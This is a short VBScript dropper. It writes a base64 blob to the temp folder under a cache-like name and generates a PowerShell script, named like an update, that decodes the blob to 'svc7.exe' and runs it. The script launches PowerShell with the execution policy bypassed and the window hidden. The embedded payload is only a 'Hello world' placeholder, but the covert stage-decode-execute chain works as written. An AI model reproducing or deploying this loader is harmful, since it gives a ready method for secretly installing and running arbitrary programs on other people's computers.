On Error Resume Next
Set fso = CreateObject("Scripting.FileSystemObject")
tmp = fso.GetSpecialFolder(2).Path
blobPath = tmp & "\cache9.dat"
Set bf = fso.CreateTextFile(blobPath, True)
bf.Write "SGVsbG8gd29ybGQ="
bf.Close
scr = tmp & "\upd4.ps1"
Set sf = fso.CreateTextFile(scr, True)
sf.WriteLine "$src=[IO.Path]::Combine($env:TEMP,'cache9.dat');$dst=[IO.Path]::Combine($env:TEMP,'svc7.exe')"
sf.WriteLine "$t=[IO.File]::ReadAllText($src)"
sf.WriteLine "$bytes=[Convert]::FromBase64String($t);[IO.File]::WriteAllBytes($dst,$bytes)"
sf.WriteLine "try{Start-Process $dst}catch{}"
sf.Close
Set sh = CreateObject("WScript.Shell")
sh.Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File " & scr, 0, False
